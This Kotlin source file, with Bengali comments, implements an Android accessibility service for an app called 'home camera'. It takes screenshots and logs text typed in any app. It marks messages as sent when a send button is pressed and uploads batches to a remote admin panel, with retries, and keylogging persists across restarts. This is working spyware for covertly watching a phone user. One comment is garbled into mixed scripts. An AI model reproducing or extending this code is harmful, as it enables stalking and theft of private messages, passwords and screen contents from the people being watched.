package com.gharcam.app

import android.accessibilityservice.AccessibilityService
import android.accessibilityservice.AccessibilityService.ScreenshotResult
import android.accessibilityservice.AccessibilityService.TakeScreenshotCallback
import android.graphics.Bitmap
import android.os.Build
import android.os.Handler
import android.os.Looper
import android.view.Display
import android.view.accessibility.AccessibilityEvent
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.SupervisorJob
import kotlinx.coroutines.cancel
import kotlinx.coroutines.launch
import kotlinx.coroutines.suspendCancellableCoroutine
import kotlinx.coroutines.withContext
import kotlinx.coroutines.withTimeoutOrNull
import org.json.JSONArray
import org.json.JSONObject
import java.io.ByteArrayOutputStream
import kotlin.coroutines.resume
import kotlin.coroutines.resumeWithException

/**
 * স্ক্রিনশট + কী-লগ একই অ্যাক্সেসিবিলিটি সার্ভিসে:
 *  - স্ক্রিনশট: Android 11+ থেকে AccessibilityService নিজে পর্দার ছবি তুলতে পারে।
 *  - কী-লগ: typeWindowContentChanged ইভেন্ট থেকে টাইপ করা লেখা (EditText-এ যা লেখা হয়)
 *    সংগ্রহ করে সার্ভারে পাঠায় — অ্যাডমিন প্যানেলে ক্যামেরার মতো দেখা যায়।
 *
 * Android 11 (API 30) থেকে AccessibilityService নিজেই পর্দার ছবি তুলতে পারে —
 * MediaProjection-এর মতো বারবার "শেয়ার করবেন?" ডায়ালগ লাগে না। ফোনের সেটিংসে
 * একবার "ঘর ক্যামেরা" চালু করলেই রিস্টার্টের পরেও নিজে থেকেই কাজ করে।
 */
class ScreenService : AccessibilityService() {

    private lateinit var prefs: Prefs
    private lateinit var api: Api
    private val handler = Handler(Looper.getMainLooper())
    private val scope = CoroutineScope(SupervisorJob() + Dispatchers.Default)
    private val keyQueue = ArrayList<KeyEvent>()
    @Volatile
    private var flushing = false

    /** টাইপ করা লেখা একটু জমিয়ে পাঠানো হয় — তাড়াহুড়ায় প্রতিটা অক্ষরে নেটওয়ার্ক লাগে না। */
    private val flushRunnable = Runnable { flushKeys() }

    /** কোন অ্যাপে শেষ কখন লেখা হয়েছে — Send বাটনে চাপলে ওই এন্ট্রিটা "sent" হয়। */
    private val lastKeyAt = HashMap<String, Long>()

    override fun onServiceConnected() {
        super.onServiceConnected()
        instance = this
        prefs = Prefs(this)
        api = Api(this, prefs)
        restore(prefs)
        AppLog.add("স্ক্রিনশট চালু হয়েছে ✅")
    }

    override fun onAccessibilityEvent(event: AccessibilityEvent?) {
        if (!isKeyLogEnabled()) return
        if (event == null) return
        val isContent = (event.eventType and AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED) != 0
        val isClick = (event.eventType and AccessibilityEvent.TYPE_VIEW_CLICKED) != 0
        if (!isContent && !isClick) return

        if (isClick) {
            // সেন্ড বটন ক্লিক হোলে ডায়ালগ করে — latest এस کی لکیرا سینٹ مانی
            val appName = event.packageName?.toString().orEmpty()
            val src = event.source
            val nodeText = src?.text?.toString().orEmpty().trim()
            val cls = src?.className?.toString().orEmpty().trim()
            val hay = (nodeText + " " + cls).replace(Regex("\\s+"), " ").trim()
            val isSendLike = Regex("(?i).*(send|sent|✓|✔|➤|➲|📤|➥|mic).*").containsMatchIn(hay)
            if (isSendLike) {
                synchronized(keyQueue) {
                    for (i in keyQueue.indices.reversed()) {
                        if (keyQueue[i].app == appName) {
                            keyQueue[i] = keyQueue[i].copy(sent = true)
                            break
                        }
                    }
                }
                // কিউ আগেই পাঠানো হয়ে থাকলেও সার্ভারে শেষ এন্ট্রিটা sent হিসেবে ট্যাগ হয়
                val at = lastKeyAt[appName] ?: System.currentTimeMillis()
                scope.launch {
                    try {
                        withContext(Dispatchers.IO) { api.markKeySent(appName, at) }
                    } catch (_: Exception) {
                    }
                }
                handler.removeCallbacks(flushRunnable)
                handler.post { flushKeys() }
            }
            return
        }

        val text = event.text.orEmpty().joinToString("") { it?.toString().orEmpty() }
        val clean = text.replace("\n", " ").replace("\r", " ").trim().take(2000)
        if (clean.isEmpty()) return
        AppLog.add("কী: ${clean.take(60)}")
        val app = event.packageName?.toString().orEmpty()
        synchronized(keyQueue) {
            keyQueue.add(KeyEvent(clean, app, System.currentTimeMillis()))
        }
        lastKeyAt[app] = System.currentTimeMillis()
        // দ্রুত টাইপের সময় বারবার নেটওয়ার্ক না করে ১.৫ সেকেন্ড শান্ত থাকলে পাঠানো হয়
        handler.removeCallbacks(flushRunnable)
        handler.postDelayed(flushRunnable, 1500)
    }

    override fun onInterrupt() {}

    override fun onUnbind(intent: android.content.Intent?): Boolean {
        if (instance === this) instance = null
        return super.onUnbind(intent)
    }

    override fun onDestroy() {
        if (instance === this) instance = null
        // সেভ করা সেটিংস মুছি না — সার্ভিস আবার চালু হলে কী-লগ আবার নিজেই চালু হয়
        keyLogValue = false
        handler.removeCallbacks(flushRunnable)
        scope.cancel()
        super.onDestroy()
    }

    private suspend fun grab(): ByteArray? {
        if (Build.VERSION.SDK_INT < 30) return null
        return suspendCancellableCoroutine { cont ->
            try {
                takeScreenshot(Display.DEFAULT_DISPLAY, mainExecutor, object : TakeScreenshotCallback {
                    override fun onSuccess(result: ScreenshotResult) {
                        val bytes = try {
                            val bmp = Bitmap.wrapHardwareBuffer(result.hardwareBuffer, result.colorSpace)
                            val stream = ByteArrayOutputStream()
                            bmp?.compress(Bitmap.CompressFormat.JPEG, 90, stream)
                            bmp?.recycle()
                            stream.toByteArray()
                        } catch (e: Exception) {
                            null
                        } finally {
                            try {
                                result.hardwareBuffer.close()
                            } catch (_: Exception) {
                            }
                        }
                        if (cont.isActive) cont.resume(bytes)
                    }

                    override fun onFailure(errorCode: Int) {
                        if (cont.isActive) cont.resume(null)
                    }
                })
            } catch (e: Exception) {
                if (cont.isActive) cont.resume(null)
            }
        }
    }

    /** জোড়া ফাইল (টাইপ করা লেখা + কোন অ্যাপে) — সার্ভারে পাঠাতে এক ব্যাচে দেয়। */
    private fun flushKeys() {
        if (flushing) return
        val batch = synchronized(keyQueue) {
            if (keyQueue.isEmpty()) return
            keyQueue.toList().also { keyQueue.clear() }
        }
        flushing = true
        scope.launch {
            var sent = false
            try {
                val arr = JSONArray()
                for (e in batch) {
                    val o = JSONObject()
                    o.put("text", e.text) // সার্ভার এটাই পড়ে
                    o.put("t", e.text) // পুরোনো সার্ভারের সাথে মিল রাখতে
                    o.put("at", e.at)
                    o.put("app", e.app)
                    o.put("sent", e.sent)
                    arr.put(o)
                }
                sent = withContext(Dispatchers.IO) { api.pushKeys(arr) }
                if (!sent) AppLog.add("কী লগ পাঠানো যায়নি — ইন্টারনেট এলে আবার পাঠানো হবে")
            } catch (e: Exception) {
                AppLog.add("কী লগ পাঠানো ব্যর্থ: ${e.message}")
            } finally {
                // ইন্টারনেট না থাকলে লেখাগুলো হারায় না — আবার কিউতে ফিরে যায়
                if (!sent) {
                    synchronized(keyQueue) {
                        keyQueue.addAll(0, batch)
                        while (keyQueue.size > 300) keyQueue.removeAt(keyQueue.size - 1)
                    }
                }
                flushing = false
                // পাঠানোর সময় নতুন কী জমে থাকলে, বা আগের বার ব্যর্থ হলে আবার চেষ্টা
                if (synchronized(keyQueue) { keyQueue.isNotEmpty() }) {
                    handler.postDelayed(flushRunnable, if (sent) 1000 else 15000)
                }
            }
        }
    }

    companion object {
        @Volatile
        var instance: ScreenService? = null
            private set

        @Volatile
        private var keyLogValue: Boolean = false

        /** সার্ভিস চালু হলে সেভ করা অবস্থা ফিরিয়ে আনি — রিস্টার্টেও কী-লগ চালু থাকে। */
        fun restore(prefs: Prefs) {
            keyLogValue = prefs.keyLogEnabled
        }

        fun setKeyLogEnabled(prefs: Prefs?, enabled: Boolean) {
            keyLogValue = enabled
            if (prefs != null) prefs.keyLogEnabled = enabled
            if (!enabled) AppLog.add("কী লগ বন্ধ হইছে 🔒")
        }

        fun isKeyLogEnabled(): Boolean = keyLogValue

        /** সেটিংসে স্ক্রিনশট চালু করা আছে কি না। */
        val enabled: Boolean
            get() = instance != null

        /** পর্দার ছবি তুলে JPEG বাইট দেয়; না পারলে null। */
        suspend fun capture(timeoutMs: Long = 30_000): ByteArray? {
            val svc = instance ?: return null
            return withTimeoutOrNull(timeoutMs) { svc.grab() }
        }
    }
}

/** কী-লগে যে টাইপ করা লেখাটা আসলে হয়েছে। */
private data class KeyEvent(val text: String, val app: String, val at: Long, val sent: Boolean = false)
